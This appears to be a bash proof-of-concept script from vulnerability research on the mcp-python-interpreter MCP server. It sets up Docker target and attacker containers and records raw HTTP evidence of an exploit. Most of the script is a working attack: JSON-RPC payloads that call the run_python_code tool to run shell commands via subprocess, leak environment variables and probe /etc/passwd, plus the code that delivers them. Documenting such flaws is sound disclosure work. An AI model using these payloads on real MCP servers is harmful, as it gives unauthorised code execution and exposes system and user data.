#!/usr/bin/env bash
# CAPTURE RAW HTTP TRAFFIC — mcp-python-interpreter RCE over HTTP
#
# Captures raw HTTP request/response pairs from the hardened PoC v4.1
# running over the Docker network between attacker and target containers.
#
# Output files (in evidence/):
#   http_request_01_initialize.txt   — MCP initialize request
#   http_response_01_initialize.txt  — MCP initialize response
#   http_request_02_tools_list.txt   — tools/list request
#   http_response_02_tools_list.txt  — tools/list response
#   http_request_03_rce.txt          — run_python_code RCE request
#   http_response_03_rce.txt         — run_python_code RCE response
#   http_request_04_env.txt          — environment disclosure request
#   http_response_04_env.txt         — environment disclosure response
#   http_request_05_file.txt         — /etc/passwd file read request
#   http_response_05_file.txt        — /etc/passwd file read response
#
# Prerequisites: Docker, python3

set -euo pipefail

TARGET_IMAGE="python:3.12-slim"
ATTACKER_IMAGE="python:3.12-slim"
TARGET_PORT=8000
TARGET_CONTAINER="mcp-evidence-target"
ATTACKER_CONTAINER="mcp-evidence-attacker"
NETWORK="mcp-evidence-net"
YZFLY_REPO="${YZFLY_REPO:-/home/teycir/ResearchAIRedTeam/tier1_code_exec/yzfly-mcp-python-interpreter}"
MCP_SDK_VERSION="1.28.1"
EVIDENCE_DIR="$(cd "$(dirname "$0")" && pwd)"
HOST_HEADER="127.0.0.1:8000"
TMPDIR="${EVIDENCE_DIR}/.tmp"

PASS=0
FAIL=0

pass() { echo "  [PASS] $1"; PASS=$((PASS+1)); }
fail() { echo "  [FAIL] $1"; FAIL=$((FAIL+1)); }

cleanup() {
    docker rm -f "$TARGET_CONTAINER" "$ATTACKER_CONTAINER" 2>/dev/null || true
    docker network rm "$NETWORK" 2>/dev/null || true
    rm -rf "$TMPDIR"
}
trap cleanup EXIT

mkdir -p "$TMPDIR"

echo "========================================================================"
echo "CAPTURE RAW HTTP TRAFFIC — mcp-python-interpreter RCE over HTTP"
echo "========================================================================"
echo "Evidence dir: $EVIDENCE_DIR"
echo ""

# ── Pre-flight ────────────────────────────────────────────────────────────────
echo "[0] Pre-flight checks..."
if [ ! -d "$YZFLY_REPO" ]; then
    echo "    FAILED: upstream repo not found at $YZFLY_REPO"
    exit 1
fi
echo "    Upstream repo found: $YZFLY_REPO"

# ── Create network ────────────────────────────────────────────────────────────
echo ""
echo "[1] Creating Docker network..."
docker network create "$NETWORK" 2>/dev/null || true
echo "    Network $NETWORK ready"

# ── Start target ──────────────────────────────────────────────────────────────
echo ""
echo "[2] Starting target container on 0.0.0.0:$TARGET_PORT..."
docker rm -f "$TARGET_CONTAINER" 2>/dev/null || true

docker run -d --name "$TARGET_CONTAINER" --network "$NETWORK" \
    -p "$TARGET_PORT:$TARGET_PORT" \
    -e MCP_TRANSPORT=streamable-http \
    -e MCP_HOST=0.0.0.0 \
    -e MCP_PORT="$TARGET_PORT" \
    -e MCP_JSON_RESPONSE=1 \
    -e PYTHONPATH=/app \
    -v "$YZFLY_REPO:/app:ro" \
    "$TARGET_IMAGE" \
    sh -c "pip install \"mcp==$MCP_SDK_VERSION\" -q && cd /app && python3 -m mcp_python_interpreter.main" >/dev/null 2>&1

echo "    Waiting for target to be ready (pip install takes ~60s)..."
TARGET_READY=0
for i in $(seq 1 100); do
    if docker exec "$TARGET_CONTAINER" python3 -c "
import socket; s=socket.socket(); s.settimeout(2); s.connect(('0.0.0.0', $TARGET_PORT)); s.close()
" 2>/dev/null; then
        TARGET_READY=1
        break
    fi
    sleep 3
done

if [ "$TARGET_READY" -ne 1 ]; then
    echo "    FAILED: target container did not become ready"
    docker logs "$TARGET_CONTAINER" 2>&1 | tail -20
    exit 1
fi

TARGET_IP=$(docker exec "$TARGET_CONTAINER" hostname -I | awk '{print $1}')
echo "    Target container $TARGET_CONTAINER listening on 0.0.0.0:$TARGET_PORT"
echo "    Target IP on $NETWORK: $TARGET_IP"

# ── Start attacker ────────────────────────────────────────────────────────────
echo ""
echo "[3] Starting attacker container..."
docker rm -f "$ATTACKER_CONTAINER" 2>/dev/null || true

docker run -d --name "$ATTACKER_CONTAINER" --network "$NETWORK" \
    "$ATTACKER_IMAGE" \
    sh -c "pip install \"mcp==$MCP_SDK_VERSION\" -q && python3 -c 'import time; time.sleep(3600)'" >/dev/null 2>&1

# Verify reachability
REACHABLE=0
for i in $(seq 1 30); do
    if docker exec "$ATTACKER_CONTAINER" python3 -c "
import urllib.request, json
data = json.dumps({'jsonrpc':'2.0','id':1,'method':'initialize','params':{'protocolVersion':'2024-11-05','capabilities':{},'clientInfo':{'name':'probe','version':'1'}}}).encode()
req = urllib.request.Request('http://$TARGET_IP:$TARGET_PORT/mcp', data=data, headers={'Content-Type':'application/json','Accept':'application/json','Host':'$HOST_HEADER'}, method='POST')
try:
    with urllib.request.urlopen(req, timeout=5) as resp:
        print(resp.status)
except Exception as e:
    print(f'ERROR: {e}')
    exit(1)
" 2>/dev/null | grep -q "200"; then
        REACHABLE=1
        break
    fi
    sleep 2
done

if [ "$REACHABLE" -ne 1 ]; then
    echo "    FAILED: attacker cannot reach target"
    exit 1
fi
echo "    Attacker can reach target at $TARGET_IP:$TARGET_PORT"

TARGET_BASE="http://$TARGET_IP:$TARGET_PORT/mcp"
SESSION_ID=""

# ── Write payloads to temp files (avoids bash quoting hell) ───────────────────
echo ""
echo "[3.5] Preparing JSON-RPC payloads..."

# Payload 1: Initialize
cat > "$TMPDIR/payload_1.json" << 'PAYLOAD1'
{"jsonrpc":"2.0","id":1,"method":"initialize","params":{"protocolVersion":"2024-11-05","capabilities":{},"clientInfo":{"name":"remote-attacker","version":"1"}}}
PAYLOAD1

# Payload 2: Tools list
cat > "$TMPDIR/payload_2.json" << 'PAYLOAD2'
{"jsonrpc":"2.0","id":2,"method":"tools/list","params":{}}
PAYLOAD2

# Payload 3: RCE — run_python_code with subprocess id
cat > "$TMPDIR/payload_3.json" << 'PAYLOAD3'
{"jsonrpc":"2.0","id":3,"method":"tools/call","params":{"name":"run_python_code","arguments":{"code":"__import__('subprocess').check_output(['id']).decode().strip()","execution_mode":"inline"}}}
PAYLOAD3

# Payload 4: Environment disclosure
cat > "$TMPDIR/payload_4.json" << 'PAYLOAD4'
{"jsonrpc":"2.0","id":4,"method":"tools/call","params":{"name":"run_python_code","arguments":{"code":"__import__('os').environ.get('HOME','')+'||'+__import__('os').environ.get('USER','')+'||'+__import__('os').environ.get('PATH','')[:40]","execution_mode":"inline"}}}
PAYLOAD4

# Payload 5: File read /etc/passwd
cat > "$TMPDIR/payload_5.json" << 'PAYLOAD5'
{"jsonrpc":"2.0","id":5,"method":"tools/call","params":{"name":"run_python_code","arguments":{"code":"import os; p='/etc/passwd'; print('exists=%s,readable=%s,size=%s' % (os.path.exists(p), os.access(p, os.R_OK), os.path.getsize(p) if os.path.exists(p) else None))","execution_mode":"inline"}}}
PAYLOAD5

echo "    Payloads written to $TMPDIR/"

# ── Helper: make HTTP call and log raw request/response ───────────────────────
make_call() {
    local label="$1"
    local payload_file="$2"
    local num="$3"

    local req_file="$EVIDENCE_DIR/http_request_$(printf '%02d' "$num")_${label}.txt"
    local resp_file="$EVIDENCE_DIR/http_response_$(printf '%02d' "$num")_${label}.txt"

    local payload
    payload=$(cat "$payload_file")

    # Write raw request to file
    {
        echo "POST /mcp HTTP/1.1"
        echo "Host: $HOST_HEADER"
        echo "Content-Type: application/json"
        echo "Accept: application/json, text/event-stream"
        echo "Content-Length: ${#payload}"
        if [ -n "$SESSION_ID" ]; then
            echo "Mcp-Session-Id: $SESSION_ID"
        fi
        echo ""
        echo "$payload"
    } > "$req_file"

    # Make the call via python on the attacker container
    # Read payload from file inside container to avoid quoting issues
    docker cp "$payload_file" "$ATTACKER_CONTAINER:/tmp/payload.json" 2>/dev/null

    local session_header=""
    if [ -n "$SESSION_ID" ]; then
        session_header="'Mcp-Session-Id': '$SESSION_ID',"
    fi

    local result
    result=$(docker exec "$ATTACKER_CONTAINER" python3 -c "
import urllib.request, json
target = '$TARGET_BASE'
with open('/tmp/payload.json') as f:
    payload = json.load(f)
data = json.dumps(payload).encode()
headers = {'Content-Type': 'application/json', 'Accept': 'application/json', 'Host': '$HOST_HEADER', $session_header}
req = urllib.request.Request(target, data=data, headers=headers, method='POST')
try:
    with urllib.request.urlopen(req, timeout=10) as resp:
        body = resp.read().decode()
        sid = resp.headers.get('Mcp-Session-Id', 'none')
        print('HTTP:' + str(resp.status))
        print('SESSION:' + str(sid))
        print('---')
        print(body)
except Exception as e:
    print('HTTP:ERROR')
    print('SESSION:none')
    print('---')
    print('ERROR:' + str(e))
" 2>/dev/null)

    local http_status
    http_status=$(echo "$result" | grep "^HTTP:" | sed 's/HTTP://' || true)
    local resp_session
    resp_session=$(echo "$result" | grep "^SESSION:" | sed 's/SESSION://' || true)
    local resp_body
    resp_body=$(echo "$result" | sed -n '/^---/,$p' | tail -n +2)

    # Update session ID from response
    if [ -n "$resp_session" ] && [ "$resp_session" != "none" ]; then
        SESSION_ID="$resp_session"
    fi

    # Write raw response to file
    {
        echo "HTTP/1.1 $http_status"
        if [ -n "$SESSION_ID" ]; then
            echo "Mcp-Session-Id: $SESSION_ID"
        fi
        echo "Content-Type: application/json"
        echo ""
        echo "$resp_body"
    } > "$resp_file"

    if [ "$http_status" = "200" ]; then
        pass "HTTP call $label ($num): HTTP 200"
    else
        fail "HTTP call $label ($num): $http_status"
    fi
}

# ── Make all HTTP calls ───────────────────────────────────────────────────────
echo ""
echo "[4] Making MCP calls and capturing raw HTTP traffic..."

# Call 1: Initialize
echo ""
echo "[4.1] MCP initialize..."
make_call "initialize" "$TMPDIR/payload_1.json" 1

# Call 2: Tools list
echo ""
echo "[4.2] Tools list..."
make_call "tools_list" "$TMPDIR/payload_2.json" 2

# Call 3: RCE
echo ""
echo "[4.3] Remote code execution..."
make_call "rce" "$TMPDIR/payload_3.json" 3

# Call 4: Environment disclosure
echo ""
echo "[4.4] Environment disclosure..."
make_call "env_disclosure" "$TMPDIR/payload_4.json" 4

# Call 5: File read /etc/passwd
echo ""
echo "[4.5] File read /etc/passwd..."
make_call "file_read" "$TMPDIR/payload_5.json" 5

# ── Summary ───────────────────────────────────────────────────────────────────
echo ""
echo "========================================================================"
echo "CAPTURE COMPLETE"
echo "========================================================================"
echo "  Passed: $PASS"
echo "  Failed: $FAIL"
echo ""
echo "Evidence files:"
ls -la "$EVIDENCE_DIR"/http_request_*.txt "$EVIDENCE_DIR"/http_response_*.txt 2>/dev/null
echo ""

if [ "$FAIL" -eq 0 ]; then
    echo "RESULT: PASS — all HTTP traffic captured successfully."
    exit 0
else
    echo "RESULT: FAIL — some captures failed."
    exit 1
fi